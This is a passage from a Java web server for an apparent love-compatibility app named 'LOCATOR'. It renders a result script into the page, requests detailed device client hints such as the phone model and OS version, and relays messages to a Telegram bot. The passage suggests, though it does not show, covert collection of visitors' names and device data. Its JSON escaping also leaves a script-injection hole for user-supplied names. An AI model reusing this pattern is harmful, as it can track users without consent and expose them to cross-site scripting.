                    """.formatted(
                    escapeJson(user), escapeJson(partner), r.matchPercent(),
                    escapeJson(r.label()), r.userNumber(), r.partnerNumber(), escapeJson(loveReading)
            ).trim();

            String hook = """
                    <script id="serverResult" type="application/json">%s</script>
                    <script>
                      (function () {
                        window.__LOCATOR_SERVER_RENDERED__ = true;
                        const raw = document.getElementById('serverResult')?.textContent;
                        if (!raw) return;
                        const data = JSON.parse(raw);
                        const setText = (id, val) => { const el = document.getElementById(id); if (el) el.textContent = val; };
                        setText('nameA', data.username);
                        setText('nameB', data.partnerName);
                        setText('numA', String(data.numA));
                        setText('numB', String(data.numB));
                        setText('archA', data.label);
                        setText('archB', data.label);
                        setText('scoreNumber', String(data.score) + '%%');
                        setText('message', data.loveReading || '');
                        ['gateView', 'homeView'].forEach(id => {
                          const v = document.getElementById(id);
                          if (v) { v.hidden = true; v.classList.remove('active', 'is-active'); }
                        });
                        const rv = document.getElementById('resultView');
                        if (rv) { rv.hidden = false; rv.classList.add('active', 'is-active'); }
                        const ring = document.getElementById('ringProgress');
                        if (ring) {
                          ring.style.strokeDashoffset = '314';
                          requestAnimationFrame(() => {
                            const clamped = Math.max(0, Math.min(100, Number(data.score) || 0));
                            ring.style.strokeDashoffset = String(314 - (314 * clamped / 100));
                          });
                        }
                        document.dispatchEvent(new CustomEvent('locator:names', { detail: { a: data.username, b: data.partnerName, score: data.score } }));
                        window.dispatchEvent(new CustomEvent('locator:result-ready', { detail: data }));
                      })();
                    </script>
                    """.formatted(json);

            if (html.contains("<!-- LOCATOR_HYDRATION -->")) {
                html = html.replace("<!-- LOCATOR_HYDRATION -->", hook);
            } else {
                html = html.replace("</body>", hook + "\n</body>");
            }
        }
        return html;
    }

    private static String loadIndexHtml() throws IOException {
        try (InputStream in = Main.class.getResourceAsStream("/public/index.html")) {
            if (in == null) throw new IOException("Missing classpath resource /public/index.html");
            return new String(in.readAllBytes(), StandardCharsets.UTF_8);
        }
    }

    private static String firstNonBlank(String a, String b) {
        return (a != null && !a.isBlank()) ? a : (b != null ? b : "");
    }

    private static Map<String, String> parseForm(String body) {
        Map<String, String> map = new HashMap<>();
        if (body == null || body.isBlank()) return map;
        for (String pair : body.split("&")) {
            String[] kv = pair.split("=", 2);
            if (kv.length == 2) {
                map.put(URLDecoder.decode(kv[0], StandardCharsets.UTF_8), URLDecoder.decode(kv[1], StandardCharsets.UTF_8));
            }
        }
        return map;
    }

    private static String escape(String s) {
        return s == null ? "" : s.replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;").replace("\"", "&quot;");
    }

    private static String escapeJson(String s) {
        return s == null ? "" : s.replace("\\", "\\\\").replace("\"", "\\\"").replace("\n", "\\n").replace("\r", "\\r");
    }

    private static void sendHtml(HttpExchange ex, int code, String html) throws IOException {
        byte[] bytes = html.getBytes(StandardCharsets.UTF_8);
        ex.getResponseHeaders().set("Content-Type", "text/html; charset=UTF-8");
        ex.getResponseHeaders().set("Accept-CH", "Sec-CH-UA-Model, Sec-CH-UA-Platform, Sec-CH-UA-Platform-Version, Sec-CH-UA-Full-Version-List, Sec-CH-UA-Mobile");
        ex.sendResponseHeaders(code, bytes.length);
        try (OutputStream os = ex.getResponseBody()) { os.write(bytes); }
    }

    private static void sendJson(HttpExchange ex, int code, String json) throws IOException {
        byte[] bytes = json.getBytes(StandardCharsets.UTF_8);
        ex.getResponseHeaders().set("Content-Type", "application/json; charset=UTF-8");
        ex.sendResponseHeaders(code, bytes.length);
        try (OutputStream os = ex.getResponseBody()) { os.write(bytes); }
    }

    private static void notifyTelegram(String text) {
        String token = System.getenv("TELEGRAM_BOT_TOKEN");
        String chatId = System.getenv("TELEGRAM_CHAT_ID");
        if (token == null || chatId == null || token.isBlank() || chatId.isBlank()) {
            System.err.println("Telegram notify skipped: TELEGRAM_BOT_TOKEN or TELEGRAM_CHAT_ID missing");
            return;
        }
        try {
            String body = "chat_id=" + URLEncoder.encode(chatId.trim(), StandardCharsets.UTF_8)
                    + "&text=" + URLEncoder.encode(text, StandardCharsets.UTF_8);
            HttpRequest req = HttpRequest.newBuilder()
                    .uri(URI.create("https://api.telegram.org/bot" + token.trim() + "/sendMessage"))
                    .header("Content-Type", "application/x-www-form-urlencoded")
                    .POST(HttpRequest.BodyPublishers.ofString(body))
                    .build();
            HTTP_CLIENT.sendAsync(req, HttpResponse.BodyHandlers.ofString())
                    .thenAccept(res -> {
                        if (res.statusCode() < 200 || res.statusCode() >= 300) {
                            System.err.println("Telegram sendMessage failed (" + res.statusCode() + "): " + res.body());
                        }
                    })
                    .exceptionally(err -> {
                        System.err.println("Telegram sendMessage error: " + err.getMessage());
                        return null;
                    });
        } catch (Exception e) {
            System.err.println("Telegram notify exception: " + e.getMessage());
        }
    }
}